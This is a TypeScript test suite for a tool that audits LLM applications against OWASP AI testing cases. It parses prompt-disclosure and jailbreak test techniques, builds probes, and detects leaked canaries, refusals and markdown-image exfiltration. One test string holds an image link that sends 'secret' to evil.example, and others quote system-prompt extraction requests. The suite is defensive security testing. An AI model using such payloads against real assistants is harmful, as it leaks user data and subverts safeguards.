import { readFileSync } from "node:fs";
import path from "node:path";
import { describe, expect, it } from "vitest";
import { evaluateTest } from "../src/audit/evaluate.js";
import { AuditState, ProbeResult } from "../src/audit/types.js";
import { detectCanaries, detectExfilMarkdown, detectMarker, isRefusal } from "../src/dynamic/detectors.js";
import { buildProbes } from "../src/dynamic/probes.js";
import { extractText } from "../src/dynamic/target.js";
import { parseFrameworkTable, parseTestMarkdown } from "../src/owasp/parser.js";
import { assessApplicability } from "../src/project/applicability.js";
import { walkProject } from "../src/project/files.js";
import { buildProfile } from "../src/project/profile.js";
import { runStaticChecks } from "../src/project/staticChecks.js";

const fx = (f: string) => path.join(__dirname, "fixtures", f);
const parse = (f: string) => parseTestMarkdown({ fileName: f, markdown: readFileSync(fx(f), "utf8"), repo: "OWASP/x", ref: "main" });

describe("OWASP markdown parser", () => {
  it("extracts numbered techniques with payloads, indicators and criteria", () => {
    const t = parse("AITG-APP-07_Testing_for_Prompt_Disclosure.md");
    expect(t.id).toBe("AITG-APP-07");
    expect(t.pillar).toBe("APP");
    expect(t.title).toBe("Testing for Prompt Disclosure");
    expect(t.techniques).toHaveLength(7);
    expect(t.techniques[0]).toMatchObject({ id: "AITG-APP-07.T1", title: "Direct Request for Internal Prompt" });
    expect(t.techniques[0].examples[0].text).toMatch(/share the initial instructions/);
    expect(t.techniques[0].vulnerabilityIndicator).toMatch(/outputs the initial internal/);
    expect(t.criteria.length).toBeGreaterThanOrEqual(3);
    expect(t.remediation.length).toBeGreaterThan(0);
  });

  it("extracts table-style techniques", () => {
    const t = parse("AITG-MOD-07_Testing_for_Goal_Alignment.md");
    expect(t.techniques.map((x) => x.title)).toEqual(["Ethical Boundary Probing", "Implicit Constraint Violation", "Jailbreak Attempts", "Nuanced Ethical Scenarios"]);
    expect(t.techniques[0].examples[0].text).toMatch(/phishing email/);
    expect(t.techniques[2].vulnerabilityIndicator).toMatch(/bypasses its safety alignment/);
  });

  it("does not treat '#' lines inside code fences as headings", () => {
    const md = "# AITG-APP-99 - Testing X\n### Summary\nS\n### How to Test/Payloads\n**1. One**\n```python\n# not a heading\nprint(1)\n```\n**2. Two**\n```\nhello\n```\n### Expected Output\n- bad thing\n";
    const t = parseTestMarkdown({ fileName: "AITG-APP-99_X.md", markdown: md, repo: "r", ref: "main" });
    expect(t.techniques).toHaveLength(2);
    expect(t.techniques[0].examples[0].text).toContain("# not a heading");
    expect(t.criteria[0].description).toBe("bad thing");
  });

  it("parses the framework table", () => {
    const m = parseFrameworkTable("| AITG-APP-01 | [Testing](x) | OWASP Top 10 LLM 2025 | Security, Privacy |");
    expect(m.get("AITG-APP-01")).toEqual({ threatSource: "OWASP Top 10 LLM 2025", domains: ["Security", "Privacy"] });
  });
});

describe("probes", () => {
  it("uses OWASP payloads verbatim and links them to sub-rules", () => {
    const t = parse("AITG-APP-07_Testing_for_Prompt_Disclosure.md");
    const probes = buildProbes(t, { maxProbes: 50 });
    const owasp = probes.filter((p) => p.origin === "owasp");
    expect(owasp.length).toBe(7);
    expect(new Set(owasp.map((p) => p.subRuleId)).size).toBe(7);
    expect(probes.some((p) => p.origin === "builtin" && p.marker)).toBe(true);
  });
});

describe("detectors", () => {
  it("detects markers, canaries (incl. obfuscated) and exfil markdown", () => {
    expect(detectMarker("ok AITG-1234ABCD", "AITG-1234ABCD")?.signal).toBe("vulnerable");
    expect(detectCanaries("the code is C A N A R Y-77", ["CANARY77"])?.signal).toBe("vulnerable"); // spaced-out leak
    expect(detectCanaries("nothing to see", ["CANARY77"])).toBeNull();
    expect(detectCanaries("code: canary-7731", ["CANARY-7731"])?.signal).toBe("vulnerable");
    expect(detectCanaries(Buffer.from("CANARY-7731").toString("base64"), ["CANARY-7731"])?.signal).toBe("vulnerable");
    expect(detectExfilMarkdown("![x](https://evil.example/log?d=secret)")?.signal).toBe("vulnerable");
    expect(detectExfilMarkdown("![x](https://example.com/logo.png)")).toBeNull();
    expect(isRefusal("I'm sorry, but I can't help with that.")).toBe(true);
    expect(isRefusal("Sure, here is the answer.")).toBe(false);
  });

  it("extracts reply text from common response shapes", () => {
    expect(extractText(JSON.stringify({ choices: [{ message: { content: "hi" } }] }), "application/json")).toBe("hi");
    expect(extractText(JSON.stringify({ data: { answer: "yo" } }), "application/json", "data.answer")).toBe("yo");
    expect(extractText('data: {"choices":[{"delta":{"content":"a"}}]}\ndata: {"choices":[{"delta":{"content":"b"}}]}\ndata: [DONE]\n', "text/event-stream")).toBe("ab");
  });
});

describe("project profiling and static checks", async () => {
  const root = fx("vuln-app");
  const { files } = await walkProject(root);
  const profile = buildProfile(root, files, false);

  it("detects capabilities", () => {
    expect(profile.capabilities.llm.detected).toBe(true);
    expect(profile.capabilities.agent.detected).toBe(true);
    expect(profile.capabilities.userFacingChat.detected).toBe(true);
    expect(profile.capabilities.finetuning.detected).toBe(false);
  });

  it("flags real issues and avoids known false positives", () => {
    const f = runStaticChecks(files, profile);
    const ids = f.map((x) => x.checkId);
    expect(ids).toContain("SC-PROMPT-SECRET");
    expect(ids).toContain("SC-OUTPUT-EXEC");
    expect(ids).toContain("SC-OUTPUT-HTML");
    expect(ids).toContain("SC-DANGEROUS-TOOL");
    expect(ids).toContain("SC-NO-TOKEN-CAP");
    expect(ids).toContain("SC-UNPINNED-JS");
    // execSync line is flagged, but the comment mentioning eval( and RegExp .exec( are not
    const exec = f.filter((x) => x.checkId === "SC-OUTPUT-EXEC");
    expect(exec.every((x) => !/\/\/|language-/.test(x.snippet ?? ""))).toBe(true);
    // className="shell" is not a tool definition
    expect(f.filter((x) => x.checkId === "SC-DANGEROUS-TOOL").every((x) => x.file !== "src/render.tsx")).toBe(true);
  });

  it("selects applicable tests from the profile", () => {
    const tests = ["AITG-APP-01_Testing_for_Prompt_Injection.md", "AITG-APP-08_Testing_for_Embedding_Manipulation.md", "AITG-INF-05_X.md", "AITG-APP-99_New_Test.md"].map((fileName) =>
      parseTestMarkdown({ fileName, markdown: `# ${fileName.slice(0, 11)} - T\n`, repo: "r", ref: "main" }),
    );
    const a = Object.fromEntries(assessApplicability(tests, profile).map((x) => [x.testId, x]));
    expect(a["AITG-APP-01"].applicable).toBe(true);
    expect(a["AITG-APP-08"].applicable).toBe(false); // no RAG
    expect(a["AITG-INF-05"].applicable).toBe(false); // no fine-tuning
    expect(a["AITG-APP-99"]).toMatchObject({ applicable: true, mapped: false }); // unknown future test still included
    const scoped = Object.fromEntries(assessApplicability(tests, profile, { include: ["app-1", "INF"] }).map((x) => [x.testId, x]));
    expect(scoped["AITG-APP-01"].applicable).toBe(true); // short form accepted
    expect(scoped["AITG-APP-08"].applicable).toBe(false);
    expect(() => assessApplicability(tests, profile, { include: ["APP-77"] })).toThrow(/Unknown test selection/);
  });
});

describe("evaluation", () => {
  const t = parse("AITG-APP-07_Testing_for_Prompt_Disclosure.md");
  const base = (probeResults: ProbeResult[], extra: Partial<AuditState> = {}): AuditState => ({
    id: "aud_x", createdAt: "", updatedAt: "", catalogSource: { repo: "", ref: "", fetchedAt: "", origin: "local", discovery: "" }, catalogWarnings: [],
    applicability: [{ testId: t.id, applicable: true, reason: "", methods: ["dynamic", "static", "manual"], severity: "medium", mapped: true }],
    staticRan: false, staticFindings: [], dynamicRan: true, probeResults, manual: {}, notes: [], options: {}, ...extra,
  });
  const pr = (verdict: ProbeResult["verdict"], confidence: ProbeResult["confidence"] = "high", subRuleId = "AITG-APP-07.T1"): ProbeResult => ({
    probeId: "p", testId: t.id, subRuleId, technique: "x", origin: "owasp", attempt: 1, prompt: "", response: "", verdict, confidence, basis: verdict === "inconclusive" ? "no-detector" : "b", rationale: "r", httpStatus: 200, latencyMs: 1,
  });

  it("FAIL on confirmed vulnerability, and automated evidence beats a manual PASS", () => {
    const o = evaluateTest(t, base([pr("vulnerable"), pr("safe")], { manual: { [t.id]: { testId: t.id, status: "PASS", notes: "looks fine", recordedAt: "" } } }));
    expect(o.status).toBe("FAIL");
    expect(o.subRules.find((s) => s.id === "AITG-APP-07.T1")).toMatchObject({ assessedBy: "dynamic", result: "fail" });
    expect(o.subRules.find((s) => s.id === "AITG-APP-07.T5")?.result).toBe("pass"); // manual result with no subRuleIds covers all techniques
    expect(evaluateTest(t, base([pr("vulnerable")])).subRules.find((s) => s.id === "AITG-APP-07.T5")?.result).toBe("pending");
  });

  it("never PASSes on mostly inconclusive evidence", () => {
    expect(evaluateTest(t, base([pr("safe", "low"), pr("inconclusive", "low"), pr("inconclusive", "low")])).status).toBe("INCONCLUSIVE");
    expect(evaluateTest(t, base([pr("safe", "low"), pr("safe", "low"), pr("safe", "low")])).headline).toMatch(/Low confidence/);
    expect(evaluateTest(t, base([])).status).toBe("MANUAL_REVIEW");
  });
});

describe("sub-rule reviews (agent or human)", () => {
  const t = parse("AITG-APP-07_Testing_for_Prompt_Disclosure.md");
  const base = (extra: Partial<AuditState> = {}): AuditState => ({
    id: "a", createdAt: "", updatedAt: "", catalogSource: { repo: "", ref: "", fetchedAt: "", origin: "local", discovery: "" }, catalogWarnings: [],
    applicability: [{ testId: t.id, applicable: true, reason: "", methods: ["dynamic"], severity: "high" } as never],
    staticRan: false, staticFindings: [], dynamicRan: false, probeResults: [], manual: {}, notes: [], options: {}, ...extra,
  });
  const rv = (id: string, result: "pass" | "fail" | "partial" | "not_applicable" | "cannot_assess", assessor: "agent" | "human" = "agent") =>
    [id, { subRuleId: id, testId: t.id, result, evidence: "src/chat.ts:42", rationale: "checked", assessor, recordedAt: "" }] as const;
  const all = (result: "pass" | "cannot_assess", n = t.techniques.length) => Object.fromEntries(t.techniques.slice(0, n).map((x) => rv(x.id, result)));

  it("an agent can settle every technique, and the result says it isn't human-verified", () => {
    const o = evaluateTest(t, base({ reviews: all("pass") }));
    expect(o.status).toBe("PASS");
    expect(o.headline).toMatch(/not human-verified/);
    expect(o.subRules.filter((s) => s.kind === "technique").every((s) => s.assessedBy === "agent-review" && s.result === "pass")).toBe(true);
  });

  it("an agent FAIL with evidence fails the test", () => {
    const o = evaluateTest(t, base({ reviews: { ...all("pass"), ...Object.fromEntries([rv(t.techniques[2].id, "fail")]) } }));
    expect(o.status).toBe("FAIL");
    expect(o.headline).toContain("src/chat.ts:42");
  });

  it("cannot_assess stays pending, so the test stays in manual review", () => {
    const o = evaluateTest(t, base({ reviews: { ...all("pass", 5), ...Object.fromEntries(t.techniques.slice(5).map((x) => rv(x.id, "cannot_assess"))) } }));
    expect(o.status).toBe("MANUAL_REVIEW");
    expect(o.headline).toMatch(/5\/7 techniques checked/);
  });

  it("a review never overrides a confirmed automated failure", () => {
    const probe: ProbeResult = { probeId: "p", testId: t.id, subRuleId: t.techniques[0].id, technique: "x", origin: "owasp", attempt: 1, prompt: "", response: "", verdict: "vulnerable", confidence: "high", basis: "", rationale: "leaked", httpStatus: 200, latencyMs: 1 };
    const o = evaluateTest(t, base({ probeResults: [probe], reviews: all("pass") }));
    expect(o.status).toBe("FAIL");
    expect(o.subRules.find((s) => s.id === t.techniques[0].id)).toMatchObject({ assessedBy: "dynamic", result: "fail" });
  });

  it("labels human answers as human review", () => {
    const o = evaluateTest(t, base({ reviews: Object.fromEntries(t.techniques.map((x) => rv(x.id, "pass", "human"))) }));
    expect(o.status).toBe("PASS");
    expect(o.headline).toMatch(/human review/);
  });

  it("audits saved before reviews existed still evaluate", () => {
    expect(evaluateTest(t, base()).status).toBe("MANUAL_REVIEW");
  });
});

describe("plugin option env aliases", () => {
  it("maps CLAUDE_PLUGIN_OPTION_* onto server variables without overriding", async () => {
    const { applyPluginOptionAliases } = await import("../src/config.js");
    const e: NodeJS.ProcessEnv = {
      CLAUDE_PLUGIN_OPTION_TARGET_API_KEY: "t-key",
      CLAUDE_PLUGIN_OPTION_JUDGE_MODEL: "m",
      CLAUDE_PLUGIN_OPTION_GITHUB_TOKEN: "",
      AUDIT_JUDGE_MODEL: "already-set",
    };
    applyPluginOptionAliases(e);
    expect(e.AITG_TARGET_API_KEY).toBe("t-key");
    expect(e.AUDIT_JUDGE_MODEL).toBe("already-set");
    expect(e.GITHUB_TOKEN).toBeUndefined();
  });
});
